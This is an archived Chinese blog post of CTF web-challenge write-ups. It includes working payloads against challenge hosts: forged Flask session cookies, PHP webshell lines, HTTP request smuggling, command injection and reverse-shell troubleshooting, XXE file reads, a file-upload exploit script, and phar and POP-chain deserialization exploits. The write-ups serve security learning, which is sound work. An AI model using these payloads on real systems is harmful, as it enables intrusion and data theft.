---
title: 刷题记录
author: AsaL1n
blog_name: A day in AsaL1n
blog_url: https://asal1n.github.io/
source_url: https://asal1n.github.io/2023/10/17/%E5%88%B7%E9%A2%98%E8%AE%B0%E5%BD%95
published_at: '2023-10-16'
archived_at: '2026-12-29'
category: 99-uncategorized
tags: []
summary: 刷题记录（持续更新）1.[NSSRound#13 Basic]flask?jwt?flask的伪造，主要还是flask_session_cookies_master的使用 注册账号 1AsaL1n/666 访问得到session
  使用工具解码 12345flask_session_cookie_manager3.py...
license: 版权归原作者所有
content_hash: sha256:2b5a474aa41ee657da62489cd0d6a1bf069e6afc1648c19a3ffab6b6438589d4
---

> **原文标题**：刷题记录
> **作者 / 博客**：AsaL1n（[A day in AsaL1n](https://asal1n.github.io/)）
> **原文链接**：<https://asal1n.github.io/2023/10/17/%E5%88%B7%E9%A2%98%E8%AE%B0%E5%BD%95>
> **发布日期**：2023-10-16 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# 刷题记录（持续更新）

## 1.[NSSRound#13 Basic]flask?jwt?

flask的伪造，主要还是flask_session_cookies_master的使用

注册账号

```
AsaL1n/666
```

访问得到session

使用工具解码

```
flask_session_cookie_manager3.py decode -c '.eJwlzjsOwjAMANC7ZGawHcd1ehnk-CNYWzoh7g4S7wTv3e515Plo--u48tbuz2h7c8bQLsYmxFQTaaiDWWBMh6224m3mAO28Yo5VACgQnWZorglk4cku5pwusSoi3SE7CnWLQlYiimVYJFs3LcYxpmqJa1q1X-Q68_hvqH2-8QYwUQ.ZJbLpQ.mQofkly52NaaUabvgE5e7vPVSL0'

b'{"_fresh":true,"_id":"c41d836a4a6242f91258c0aad1d9c07f7f479e50834bd95bf00160d329d8eb902adce4c6ac4ec6dbfddecc0e31623adf148222dba1f2673a8f4155988f6c8eaf","_user_id":"2"}'
```

加密，密钥在修改密码的地方

```
flask_session_cookie_manager3.py encode -s 'th3f1askisfunny' -t "{'_fresh':'true','_id':'c41d836a4a6242f91258c0aad1d9c07f7f479e50834bd95bf00160d329d8eb902adce4c6ac4ec6dbfddecc0e31623adf148222dba1f2673a8f4155988f6c8eaf','_user_id':'1'}"

.eJwlzjsOwjAMANC7ZGawHcd1uAxy_BGsLZ0QdwfE-Lb3arfa87i3a3vuZ7ZLuz3iC2cM7WJsQkw1kYY6mAXGdNhqK95mDtDOK-ZYBYAC0WmG5ppAFp7sYs7pEqsi0h2yo1C3KGQloliGRbJ102IcY6qWuKbVL3Ieuf832N4fI0YwlA.ZJbNxg.mlyXN99cSeWkcV431shr1JM4uOU
```

问题：

### flask的使用和报错解决（席八）

1.执行指令集合:

```
usage: flask_session_cookie_manager{2,3}.py encode [-h] -s <string> -t <string>

optional arguments:
  -h, --help            show this help message and exit
  -s <string>, --secret-key <string>
                        Secret key
  -t <string>, --cookie-structure <string>
                        Session cookie structure、

 usage: flask_session_cookie_manager{2,3}.py decode [-h] [-s <string>] -c <string>

optional arguments:
  -h, --help            show this help message and exit
  -s <string>, --secret-key <string>
                        Secret key
  -c <string>, --cookie-value <string>
                        Session cookie value
```

使用中出现的问题

1.弹出

quote>

冒号没有闭合的问题，闭合就好了

2.输入的加密的时候的-s选项，就算没有密钥也必须要加上

3.错误“usage: flask_session_cookie_manager3.py [-h] {encode,decode} …”

这里的处理方式是-s和-t都需要添加“”作为参数包裹

4.错误“Encoding error] malformed node or string on line 1: <ast.Name object at 0x7f755d8a04c0”

额是-t参数里面单双引号的问题

```
"{'_fresh':'true','_id':'c41d836a4a6242f91258c0aad1d9c07f7f479e50834bd95bf00160d329d8eb902adce4c6ac4ec6dbfddecc0e31623adf148222dba1f2673a8f4155988f6c8eaf','_user_id':'2'}"
(正确)

'{"_fresh":'true',"_id":"c41d836a4a6242f91258c0aad1d9c07f7f479e50834bd95bf00160d329d8eb902adce4c6ac4ec6dbfddecc0e31623adf148222dba1f2673a8f4155988f6c8eaf","_user_id":"2"}'
（报错）
```

## 2.[NSSRound#13 Basic]信息收集

(好玩好玩好玩好玩)

开始用dirsearch去扫描

扫出来

```
index.php/login
/cgi-bin/testcgi
/cgi/bin/printenv
index.php
```

index存在文件包含

```php
<?php
    $file = $_GET['file'];
	if(isset($file)){
        echo file_get_contents($file);
    }
	else{
        highlight_file(__FILE__);
    }
?>
```

读文件可以读出index.php和/etc/passwd

尝试写文件

```php
?file=php://input
POST发包
<?PHP fputs(fopen('shell.php','w'),'<?php @eval($_POST[cmd])?>');?>
```

好像不能生成shell.php的文件，可能是没有写文件权限（或者是奇奇怪怪的问题）

到这里就卡住了

nikto扫一扫，有个trace的OVB

抓包得到apache2.455的版本，查查有没有成型的cve

还真有，靠

### CVE-2023-25690 Apache HTTP Server 请求走私漏洞

参考这篇文章

[CVE-2023-25690 Apache HTTP Server 请求走私漏洞 分析与利用_黑客技术 (hackdig.com)](http://www.hackdig.com/03/hack-949961.htm)

读取Apache配置文件

RewriteRule “^/nssctf/(.*)” “<http://backend-server:8080/index.php?id=$1>“ [P] ProxyPassReverse “/nssctf/“ “<http://backend-server:8080/>“

制造一个走私包

### http走私

前端服务器负责安全控制，只有被允许的请求才能转发给后端服务器，而后端服务器无条件的相信前端服务器转发过来的全部请求，并对每一个请求都进行响应。在这种情况下可以利用HTTP请求走私，将无法访问的请求走私给后端服务器以获得响应。

前后端对web请求的分析方式不同，可能存在两个不同的分析方式，在对http请求的过程中存在问题

详情看[详细笔记+实验：HTTP请求走私 - FreeBuf网络安全行业门户](https://www.freebuf.com/articles/web/243652.html)

这里尝试访问一个不存在的/abc端口，走私一个访问flag.txt

```
GET /nssctf/abc%20HTTP/1.1%0d%0aHost:%20127.0.0.1%0d%0a%0d%0aGET%20/flag.txt HTTP/1.1

前半是一个404，后半走私了一个http请求，成功得到flag
```

## 3.[NSSRound#13 Basic]ez_factors

/factors/后面的字符被作为分解质因数数据

可以进行命令执行

尝试1|env，得到奇怪的数字

过滤了回显端口，只会回显数字和；

蛮简单的一道题目，出了好多问题

### /对路由的破坏和绕过

题目告诉我flag在/flag上面，当我使用尝试cat /flag的时候，会破坏浏览器路由，无法直接传值给后端，解决方法是

```
cd ..;cd ..;cd ..;cd ..;cd ..;cat flag
```

反弹shell的时候/也会破坏路由，可以base64绕过

xxxxxxxx|base64 -d

### 反弹shell小小总结

这题想要反弹shell，怎么弹都不不行，md自己kali也弹不到vps上面，牛魔的

1.常见反弹shell方式

[反弹Shell，看这一篇就够了-腾讯云开发者社区-腾讯云 (tencent.com)](https://cloud.tencent.com/developer/article/1818091)

很全了，懒得总结

2.反弹不成功的问题

```
错误1.bash: /dec/tcp/47.120.0.245/2333: 没有那个文件或目录
```

使用kali检验自己的vps是不是坏了的时候发现的

kali用的是ubuntu,而ubuntu默认是没开bash的网络重定向选项，也就是–enable-net-redirections选项，只要把这个选项加上就好了

```
apt-get update &> /dev/null
apt-get -y install gcc make &> /dev/null
./configure --enable-net-redirections
```

执行开启就好了

```
错误2.crul尝试3232端口，没有监听到东西
```

防火墙没开，当然curl没反应

```
ufw status(乌班图)//查看防火墙状态
ufw allow 3232//开放3232端口
```

这题使用od解答

od -t d1 flag得到8进制，解码就好了

### od用法

od 命令用于将指定文件内容以八进制、十进制、十六进制、浮点格式或 ASCII 编码字符方式显示，通常用于显示或查看文件中不能直接显示在终端的字符。od 命令系统默认的显示方式是八进制

[(7条消息) Linux od 命令详细介绍及用法实例_od命令用法_Reverse-xiaoyu的博客-CSDN博客](<https://blog.csdn.net/qq_40085614/article/details/119532314#:~:text=Linux> od 命令详细介绍及用法实例 1 1.功能 od 命令用于将指定文件内容以八进制、十进制、十六进制、浮点格式或 ASCII,for file offsets. … 4 4.用法示例 （1）设置第一列偏移地址以十进制显示。 )

## 4.[MoeCTF 2022]ezphp

短小但是很有益

上来给了源码

```php
 <?php
highlight_file('source.txt');
echo "<br><br>";
$flag = 'xxxxxxxx';
$giveme = 'can can need flag!';
$getout = 'No! flag.Try again. Come on!';
if(!isset($_GET['flag']) && !isset($_POST['flag'])){
    exit($giveme);
}
if($_POST['flag'] === 'flag' || $_GET['flag'] === 'flag'){
    exit($getout);
}
foreach ($_POST as $key => $value) {
    $$key = $value;
}
foreach ($_GET as $key => $value) {
    $$key = $$value;
}
echo 'the flag is : ' . $flag;
?>
```

这题一步一步执行下来，会直接给出flag

首先如果没有post和get就会直接exit弹出

如果post或者get一个值等于flag的就会exit

重点在后面的foreach函数里面

### foreach函数 $(foreach VAR,LIST,TEXT)

函数功能：这个函数的工作过程是这样的：如果需要（存在变量或者函数的引用），首先展开变量“VAR”和“LIST”的引用；而表达式“TEXT”中的变量引用不展开。执行时把“LIST”中使用空格分割的单词依次取出赋值给变量“VAR”，然后执行“TEXT”表达式。重复直到“LIST”的最后一个单词（为空时结束）。“TEXT”中的变量或者函数引用在执行时才被展开，因此如果在“TEXT”中存在对“VAR”的引用，那么“VAR”的值在每一次展开式将会到的不同的值。

这里调用了$_GET和 $_POST 两个超级全局变量，就是对我们传入的值转换为键值对储存

```
传入a=flag
会转换为{$key=a:$value:flag}两个键值对
```

后面定义了一个$$key变量等于$value

就是转换为$a=flag。

如果按照要求，传入一个flag值，这个值的大小会吧原来的$flag覆盖掉，导致没有flag

注意到$$key = $$value;

这里可以使用变量覆盖

使用一个$b先把flag的值储存下来，然后再重新赋值给flag

```
运行即$$b=$flag;$flag=$b
```

传入a=flag&flag=a

变量覆盖，好玩

## 5.NSSCTFRound#7 O0O

昏过去啦，但是学了很多

打开靶机，nothing here

常规的dirsearch扫描，扫描出一个.DS_Store的文件

### .DS_Store泄露

.DS_Store是Mac OS保存文件夹的自定义属性的隐藏文件，如文件的图标位置或背景色，相当于Windows的desktop.ini。

使用工具 <https://github.com/lijiejie/ds_store_exp>

python ds_store_exp.py url/.DS_Store

下载了index.php和NsScTf.php文件

以下是源码

```php
 <?php
error_reporting(0);
highlight_file(__FILE__);

$NSSCTF = $_GET['NSSCTF'] ?: '';
$NsSCTF = $_GET['NsSCTF'] ?: '';
$NsScTF = $_GET['NsScTF'] ?: '';
$NsScTf = $_GET['NsScTf'] ?: '';
$NSScTf = $_GET['NSScTf'] ?: '';
$nSScTF = $_GET['nSScTF'] ?: '';
$nSscTF = $_GET['nSscTF'] ?: '';

if ($NSSCTF != $NsSCTF && sha1($NSSCTF) === sha1($NsSCTF)) {
    if (!is_numeric($NsScTF) && in_array($NsScTF, array(1))) {
        if (file_get_contents($NsScTf) === "Welcome to Round7!!!") {
            if (isset($_GET['nss_ctfer.vip'])) {
                if ($NSScTf != 114514 && intval($NSScTf, 0) === 114514) {
                    $nss = is_numeric($nSScTF) and is_numeric($nSscTF) !== "NSSRound7";
                    if ($nss && $nSscTF === "NSSRound7") {
                        if (isset($_POST['submit'])) {
                            $file_name = urldecode($_FILES['file']['name']);
                            $path = $_FILES['file']['tmp_name'];
                            if(strpos($file_name, ".png") == false){
                                die("NoO0P00oO0! Png! pNg! pnG!");
                            }
                            $content = file_get_contents($path);
                            $real_content = '<?php die("Round7 do you like");'. $content . '?>';
                            $real_name = fopen($file_name, "w");
                            fwrite($real_name, $real_content);
                            fclose($real_name);
                            echo "OoO0o0hhh.";
                        } else {
                            die("NoO0oO0oO0!");
                        }
                    } else {
                        die("N0o0o0oO0o!");
                    }
                } else {
                    die("NoOo00O0o0!");
                }
            } else {
                die("Noo0oO0oOo!");
            }
        } else {
            die("NO0o0oO0oO!");
        }
    } else {
        die("No0o0o000O!");
    }
} else {
    die("NO0o0o0o0o!");
}
```

（会死）

一个一个来看

```php
1.if ($NSSCTF != $NsSCTF && sha1($NSSCTF) === sha1($NsSCTF))
sha1碰撞 这里直接使用数组绕过 null===null
```

```php
2.   if (!is_numeric($NsScTF) && in_array($NsScTF, array(1)))
    判断书不是数字，然后判断在不在array里面
```

这里需要使用%00截断

### %00截断

0x00，%00，/00之类的截断，都是一样的，只是不同表示而已

%00是null的编码

1%00不是数字，但是in_array函数里面变成了1（null），null被去掉了，于是就绕过了这一层

```php
3. if (file_get_contents($NsScTf) === "Welcome to Round7!!!")
直接data伪协议就好data://text/plain,Welcome to Round7!!!
4.if (isset($_GET['nss_ctfer.vip']))
传值变量名字里面_是非法的，可以使用[，传入后解析成_
5. if ($NSScTf != 114514 && intval($NSScTf, 0) === 114514)
intval 默认转化成10进制，这里可以114514e1绕过
6.  $nss = is_numeric($nSScTF) and is_numeric($nSscTF) !== "NSSRound7";
                    if ($nss && $nSscTF === "NSSRound7")
 这里nss直接传值成1，后面的变量nSscTF在is_numeric函数转化之后是0或1所以没啥影响直接传NSSRound就好

```

接下来代码分析

```php
 if (isset($_POST['submit'])) {
$file_name = urldecode($_FILES['file']['name']);
$path = $_FILES['file']['tmp_name'];
if(strpos($file_name, ".png") == false){
                die("NoO0P00oO0! Png! pNg! pnG!");}
$content = file_get_contents($path);
$real_content = '<?php die("Round7 do you like");'. $content . '?>';
$real_name = fopen($file_name, "w");
 fwrite($real_name, $real_content);
 fclose($real_name);
```

随便传一个submit的值

然后会将上传文件的名字和后缀进行一次url解码，然后path变量记录上传文件

上传的内容会被添加到 ‘<?php die(“Round7 do you like”);’后面

path存在伪协议利用的点

思路是先上传一个base64加密的恶意语句，然后使用base64解密文件，让前面的die函数无法正常执行

最终exp

```python
import requests
import base64
import re
url =‘http://node2.anna.nssctf.cn:28994/Ns_SCtF.php?NSSCTF[]=1&NsSCTF[]=2&NsScTF=1%00&NsScTf=data://text/plain,Welcome%20to%20Round7!!!&nss[ctfer.vip=1&NSScTf=114514e1&nSscTF=NSSRound7&nSScTF=1’
data={‘submit’:1}
file1=str(base64.b64encode(b"<?php @eval($_POST[‘a’]);“))
file2=re.findall(r"b’(.*?)'”,file1)[0]
text1={‘file’:(‘3.png.php’,f"a{file2}“)}
text2={‘flie’:(‘%70%68%70%3a%2f%2f%66%69%6c%74%65%72%2f%63%6f%6e%76%65%72%74%2e%62%61%73%65%36%34%2d%64%65%63%6f%64%65%2f%72%65%73%6f%75%72%63%65%3d%31%2e%70%6e%67%2e%70%68%70’, f"aaa{file2}”)}
a1=requests.post(url,data=data,files=text1)
if(a1.status_code==200):print(‘200’)
a2=requests.post(url,data=data,files=text2)
if(a2.status_code==200):print(‘200’)
```

## 6.[HNCTF 2022 WEEK3]ssssti

fenjing一把梭算了

```
python -m fenjing crack --url http://node2.anna.nssctf.cn:28975/ --method GET --inputs name
```

## 7.[HNCTF 2022 WEEK2]Canyource

(还是先提升自己的代码审计功底罢（悲）)

上来给了源码

```php
<?php
highlight_file(__FILE__);
if(isset($_GET['code'])&&!preg_match('/url|show|high|na|info|dec|oct|pi|log|data:\/\/|filter:\/\/|php:\/\/|phar:\/\//i', $_GET['code'])){
if(';' === preg_replace('/[^\W]+\((?R)?\)/', '', $_GET['code'])) {
    eval($_GET['code']);}
else
    die('nonono');}
else
    echo('please input code');
?>
```

第一部分是get传参数传一个code，过滤了一堆

重点在后面的

```php
';' === preg_replace('/[^\W]+\((?R)?\)/', '', $_GET['code']))
```

正则表达式模式’/[^\W]+((?R)?)/‘的含义是匹配一个或多个非单词字符，后面跟着一个括号和可选的递归子模式。

加入传入a(a),在递归的过程中，将a()替换为空，过滤结果是a

简单的无参数rce

eval(end(current(get_defined_vars())));&shekk=system(%27cat%20f*%27);

之前博客说过，就不细说了

## 8.[NCTF 2019]Fake XML cookbook

简单的xml注入

f12能看到源码

```php
function doLogin(){
	var username = $("#username").val();
	var password = $("#password").val();
	if(username == "" || password == ""){
		alert("Please enter the username and password!");
		return;
	}

	var data = "<user><username>" + username + "</username><password>" + password + "</password></user>";
    $.ajax({
        type: "POST",
        url: "doLogin.php",
        contentType: "application/xml;charset=utf-8",
        data: data,
        dataType: "xml",
        anysc: false,
        success: function (result) {
        	var code = result.getElementsByTagName("code")[0].childNodes[0].nodeValue;
        	var msg = result.getElementsByTagName("msg")[0].childNodes[0].nodeValue;
        	if(code == "0"){
        		$(".msg").text(msg + " login fail!");
        	}else if(code == "1"){
        		$(".msg").text(msg + " login success!");
        	}else{
        		$(".msg").text("error:" + msg);
        	}
        },
        error: function (XMLHttpRequest,textStatus,errorThrown) {
            $(".msg").text(errorThrown + ':' + textStatus);
        }
    });
```

在这里

```
"<user><username>" + username + "</username><password>" + password + "</password></user>";
```

储存数据之后发包给”doLogin.php”,

这里存在xxe的问题

```
<!DOCTYPE root[
        <!ENTITY  xxe SYSTEM "php://filter/read=convert.base64-encode/resource=/etc/passwd">//文件路径
]>
<root><name>&xxe;</name></root>
```

直接file读取文件，一下子就读取出来了，下机

## 9[CISCN 2019华北Day1]Web1

正常注册，随便上传个文件，下载文件存在任意文件读取

```php
POST /download.php HTTP/1.1
Host: node2.anna.nssctf.cn:28904
Content-Length: 32
Cache-Control: max-age=0
Upgrade-Insecure-Requests: 1
Origin: http://node2.anna.nssctf.cn:28904
Content-Type: application/x-www-form-urlencoded
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/102.0.5005.63 Safari/537.36
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.9
Referer: http://node2.anna.nssctf.cn:28904/index.php
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Cookie: PHPSESSID=a2250543f2a5b83205b9b194f9db8d79
Connection: close

filename=/var/www/html/index.php
```

### 任意文件下载

这里读文件的时候使用的是绝对路径

/var/www/html/index.php

也可以使用相对路径

这里在download.php路劲下，使用../退回到上层

../../index.php

以下是读出来的

index.php

```php
<?php
include "class.php";
$a = new FileList($_SESSION['sandbox']);
$a->Name();
$a->Size();
?>
```

download.php

```php
<?php
session_start();
if (!isset($_SESSION['login'])) {
    header("Location: login.php");
    die();
}

if (!isset($_POST['filename'])) {
    die();
}

include "class.php";
ini_set("open_basedir", getcwd() . ":/etc:/tmp");

chdir($_SESSION['sandbox']);
$file = new File();
$filename = (string) $_POST['filename'];
if (strlen($filename) < 40 && $file->open($filename) && stristr($filename, "flag") === false) {
    Header("Content-type: application/octet-stream");
    Header("Content-Disposition: attachment; filename=" . basename($filename));
    echo $file->close();
} else {
    echo "File not exist";
}
?>
```

class.php

```php
<?php
error_reporting(0);
$dbaddr = "127.0.0.1";
$dbuser = "root";
$dbpass = "root";
$dbname = "dropbox";
$db = new mysqli($dbaddr, $dbuser, $dbpass, $dbname);

class User {
    public $db;
    public function __construct() {
        global $db;
        $this->db = $db;
    }

    public function user_exist($username) {
        $stmt = $this->db->prepare("SELECT `username` FROM `users` WHERE `username` = ? LIMIT 1;");
        $stmt->bind_param("s", $username);
        $stmt->execute();
        $stmt->store_result();
        $count = $stmt->num_rows;
        if ($count === 0) {
            return false;
        }
        return true;
    }

    public function add_user($username, $password) {
        if ($this->user_exist($username)) {
            return false;
        }
        $password = sha1($password . "SiAchGHmFx");
        $stmt = $this->db->prepare("INSERT INTO `users` (`id`, `username`, `password`) VALUES (NULL, ?, ?);");
        $stmt->bind_param("ss", $username, $password);
        $stmt->execute();
        return true;
    }

    public function verify_user($username, $password) {
        if (!$this->user_exist($username)) {
            return false;
        }
        $password = sha1($password . "SiAchGHmFx");
        $stmt = $this->db->prepare("SELECT `password` FROM `users` WHERE `username` = ?;");
        $stmt->bind_param("s", $username);
        $stmt->execute();
        $stmt->bind_result($expect);
        $stmt->fetch();
        if (isset($expect) && $expect === $password) {
            return true;
        }
        return false;
    }

    public function __destruct() {
        $this->db->close();
    }
}

class FileList {
    private $files;
    private $results;
    private $funcs;

    public function __construct($path) {
        $this->files = array();
        $this->results = array();
        $this->funcs = array();
        $filenames = scandir($path);

        $key = array_search(".", $filenames);
        unset($filenames[$key]);
        $key = array_search("..", $filenames);
        unset($filenames[$key]);

        foreach ($filenames as $filename) {
            $file = new File();
            $file->open($path . $filename);
            array_push($this->files, $file);
            $this->results[$file->name()] = array();
        }
    }

    public function __call($func, $args) {
        array_push($this->funcs, $func);
        foreach ($this->files as $file) {
            $this->results[$file->name()][$func] = $file->$func();
        }
    }

    public function __destruct() {
        $table = '<div id="container" class="container"><div class="table-responsive"><table id="table" class="table table-bordered table-hover sm-font">';
        $table .= '<thead><tr>';
        foreach ($this->funcs as $func) {
            $table .= '<th scope="col" class="text-center">' . htmlentities($func) . '</th>';
        }
        $table .= '<th scope="col" class="text-center">Opt</th>';
        $table .= '</thead><tbody>';
        foreach ($this->results as $filename => $result) {
            $table .= '<tr>';
            foreach ($result as $func => $value) {
                $table .= '<td class="text-center">' . htmlentities($value) . '</td>';
            }
            $table .= '<td class="text-center" filename="' . htmlentities($filename) . '"><a href="#" class="download">下载</a> / <a href="#" class="delete">删除</a></td>';
            $table .= '</tr>';
        }
        echo $table;
    }
}

class File {
    public $filename;

    public function open($filename) {
        $this->filename = $filename;
        if (file_exists($filename) && !is_dir($filename)) {
            return true;
        } else {
            return false;
        }
    }

    public function name() {
        return basename($this->filename);
    }

    public function size() {
        $size = filesize($this->filename);
        $units = array(' B', ' KB', ' MB', ' GB', ' TB');
        for ($i = 0; $size >= 1024 && $i < 4; $i++) $size /= 1024;
        return round($size, 2).$units[$i];
    }

    public function detele() {
        unlink($this->filename);
    }

    public function close() {
        return file_get_contents($this->filename);
    }
}
?>
```

delete.php

```php
<?php
session_start();
if (!isset($_SESSION['login'])) {
    header("Location: login.php");
    die();
}

if (!isset($_POST['filename'])) {
    die();
}

include "class.php";

chdir($_SESSION['sandbox']);
$file = new File();
$filename = (string) $_POST['filename'];
if (strlen($filename) < 40 && $file->open($filename)) {
    $file->detele();
    Header("Content-type: application/json");
    $response = array("success" => true, "error" => "");
    echo json_encode($response);
} else {
    Header("Content-type: application/json");
    $response = array("success" => false, "error" => "File not exist");
    echo json_encode($response);
}
?>
```

upload.php

```php
<?php
session_start();
if (!isset($_SESSION['login'])) {
    header("Location: login.php");
    die();
}

include "class.php";

if (isset($_FILES["file"])) {
    $filename = $_FILES["file"]["name"];
    $pos = strrpos($filename, ".");
    if ($pos !== false) {
        $filename = substr($filename, 0, $pos);
    }

    $fileext = ".gif";
    switch ($_FILES["file"]["type"]) {
        case 'image/gif':
            $fileext = ".gif";
            break;
        case 'image/jpeg':
            $fileext = ".jpg";
            break;
        case 'image/png':
            $fileext = ".png";
            break;
        default:
            $response = array("success" => false, "error" => "Only gif/jpg/png allowed");
            Header("Content-type: application/json");
            echo json_encode($response);
            die();
    }

    if (strlen($filename) < 40 && strlen($filename) !== 0) {
        $dst = $_SESSION['sandbox'] . $filename . $fileext;
        move_uploaded_file($_FILES["file"]["tmp_name"], $dst);
        $response = array("success" => true, "error" => "");
        Header("Content-type: application/json");
        echo json_encode($response);
    } else {
        $response = array("success" => false, "error" => "Invaild filename");
        Header("Content-type: application/json");
        echo json_encode($response);
    }
}
?>
```

phar的思路还是不清晰，还得多思考

在class的file类里，delect()函数使用了unlink（）函数，故存在phar反序列化的可能。

寻找尝试

注意到

user类里面存在$this->db->close();

本来应该是想要调用mysql语句，但是在file类里面也存在close()，可以读取任意文件

filelist类里面有call

```php
public function __call($func, $args) {
        array_push($this->funcs, $func);
        foreach ($this->files as $file) {
            $this->results[$file->name()][$func] = $file->$func();
```

注意到

user()destruct定义了一个db的全局变量，可以覆写db为其他类，然后调用close，触发call，然后传入file的close类里面然后读取flag

猜测可能是flag.txt

exp如下

```php
<?php
class User {
    public $db;
}
class File {
    public $filename;
    public function __construct($filename){
        $this->filename=$filename;
    }
}

class FileList {
    private $files;
    private $results;
    private $funcs;
    public function __construct(){
        $this->files=array();
        $a=new File('/flag.txt');
        array_push($this->files,$a);
    }
}
$a=new User();
$b=new FileList();
$a->db=$b;
$phar = new Phar('web1.phar');
$phar -> stopBuffering();
$phar -> setStub('GIF89a'.'<?php __HALT_COMPILER();?>');
$phar -> addFromString('test.txt','test');
$phar -> setMetadata($a);
$phar -> stopBuffering();
?>
```

改后缀上传，然后在删除页面抓包，phar伪协议读出flag

## 10.[羊城杯 2020]easyphp

打开就有源码

```php
<?php
    $files = scandir('./');
    foreach($files as $file) {
        if(is_file($file)){
            if ($file !== "index.php") {
                unlink($file);
            }
        }
    }
    if(!isset($_GET['content']) || !isset($_GET['filename'])) {
        highlight_file(__FILE__);
        die();
    }
    $content = $_GET['content'];
    if(stristr($content,'on') || stristr($content,'html') || stristr($content,'type') || stristr($content,'flag') || stristr($content,'upload') || stristr($content,'file')) {
        echo "Hacker";
        die();
    }
    $filename = $_GET['filename'];
    if(preg_match("/[^a-z\.]/", $filename) == 1) {
        echo "Hacker";
        die();
    }
    $files = scandir('./');
    foreach($files as $file) {
        if(is_file($file)){
            if ($file !== "index.php") {
                unlink($file);
            }
        }
    }
    file_put_contents($filename, $content . "\nHello, world");
?>
```

具体内容就是传入文件名字，然后文件内容会被输出在文件，加上一句hellow world

直接试着写一个🐎

php @eval($_POST[%27a%27]);?

ok，失败了，悲

这里直接输出了，写的可执行内容被注释掉了

这里可能是后台设置了对php文件的解析，这里只能解析index.php

但是index没办法被修改，卡住了，搜搜题看看

查到了

### php_value auto_append_file

如果需要将文件require到所有页面的顶部与底部。

第一种方法：在所有页面的顶部与底部都加入require语句。
例如：

```php
require(``'header.php'``);
//页面正文内容部分
require(``'footer.php'``);
```

但这种方法如果需要修改顶部或底部require的文件路径，则需要修改所有页面文件。而且需要每个页面都加入require语句，比较麻烦。

第二种方法：使用auto_prepend_file与auto_append_file在所有页面的顶部与底部require文件。

php.ini中有两项：

auto_prepend_file 在页面顶部加载文件
auto_append_file 在页面底部加载文件

使用这种方法可以不需要改动任何页面，当需要修改顶部或底部require文件时，只需要修改auto_prepend_file与auto_append_file的值即可。

在这里可以加载文件

在文件底部写入#php system('cat /fla*');?

#是.hatccess文件特有的写入形式

使用

php_value auto_prepend_file .htaccess

写入.htaccess文件内，此时会显示.htaccess文件的内容，输出

绕过这里的过滤可以使用\去绕过

## [UUCTF]ezpop

给了源码

```php
<?php
//flag in flag.php
error_reporting(0);
class UUCTF{
    public $name,$key,$basedata,$ob;
    function __construct($str){
        $this->name=$str;
    }
    function __wakeup(){
    if($this->key==="UUCTF"){
            $this->ob=unserialize(base64_decode($this->basedata));
        }
        else{
            die("oh!you should learn PHP unserialize String escape!");
        }
    }
}
class output{
    public $a;
    function __toString(){
        $this->a->rce();
    }
}
class nothing{
    public $a;
    public $b;
    public $t;
    function __wakeup(){
        $this->a="";
    }
    function __destruct(){
        $this->b=$this->t;
        die($this->a);
    }
}
class youwant{
    public $cmd;
    function rce(){
        eval($this->cmd);
    }
}
$pdata=$_POST["data"];
if(isset($pdata))
{
    $data=serialize(new UUCTF($pdata));
    $data_replace=str_replace("hacker","loveuu!",$data);
    unserialize($data_replace);
}else{
    highlight_file(__FILE__);
}
?>
```

给了源码，传入一个data=尝试下

O:5:”UUCTF”:4:{s:4:”name”;s:3:”exp”;s:3:”key”;N;s:8:”basedata”;N;s:2:”ob”;N;}

传入的部分来到了exp这里

分析类里面的联系

nothing的die函数会返还一个字符串触发tostring();

然后触发rce();

这里的wakeup（）方法会过滤a传入的东西

由于php版本为7.4，不能修改成员数量去绕过，这里选择指针

```php
a=&b
```

类似b为a的指针，后面修改b的时候会一并修改a

exp如下

```php
<?php
class UUCTF{
    public $name,$key,$basedata,$ob;
    function __construct($str){
        $this->name=$str;
    }
    function __wakeup(){
    if($this->key==="UUCTF"){
            $this->ob=unserialize(base64_decode($this->basedata));
        }
        else{
            die("oh!you should learn PHP unserialize String escape!");
        }
    }
}
class output{
    public $a;
    function __toString(){
        $this->a->rce();
    }
}
class nothing{
    public $a;
    public $b;
    public $t;
}
class youwant{
    public $cmd;
    function rce(){
        eval($this->cmd);
    }
}
$data=serialize(new UUCTF("exp"));
//$nothing=new nothing();
//$nothing->a="echo ('die')";
//serialize($nothing);
echo $data;
$exp=new nothing();
$exp->a=&$exp->b;
$exp->t=new output();
$exp->t->a=new youwant();
$exp->t->a->cmd="system('cat flag.php');";
echo "\ ";
echo (serialize($exp));
?>
```

然后没法直接传入，这里需要编码base64，转换

O:5:”UUCTF”:4:{s:4:”name”;s:3:”exp”;s:3:”key”;N;s:8:”basedata”;N;s:2:”ob”;N;}

O:7:”nothing”:3:{s:1:”a”;N;s:1:”b”;R:2;s:1:”t”;O:6:”output”:1:{s:1:”a”;O:7:”youwant”:1:{s:3:”cmd”;s:23:”system(‘cat flag.php’);”;}}}

对照我们的payload和直接输出的data

插入点是exp的地方

“;s:3:”key”;N;s:8:”basedata”:s:176:”Tzo3OiJub3RoaW5nIjozOntzOjE6ImEiO047czoxOiJiIjtSOjI7czoxOiJ0IjtPOjY6Im91dHB1dCI6MTp7czoxOiJhIjtPOjc6InlvdXdhbnQiOjE6e3M6MzoiY21kIjtzOjIzOiJzeXN0ZW0oJ2NhdCBmbGFnLnBocCcpOyI7fX19”;s:2:”ob”;N;}”

这里需要用字符串逃逸

## php反序列化字符串逃逸

反序列化的过程是有一定识别范围的，在这个范围之外的字符都会被忽略，不影响反序列化的正常进行。而且可以看到反序列化字符串都是以`";}`结束的，那如果把`";}`添入到需要反序列化的字符串中（除了结尾处），就能让反序列化提前闭合结束，后面的内容就相应的丢弃了。

反序列化的时候php会根据s所指定的字符长度去读取后边的字符。如果指定的长度错误则反序列化就会失败

可以反序列化类中不存在的元素

$data_replace=str_replace(“hacker”,”loveuu!”,$data);

这里运行后会让每一个hacker变成loveuu！

这里可以构造特定长度恶意语句，将正常的序列化数据挤出原定的pdata内，从而被恶意解析

一个hacker可以多一个字符串

```python
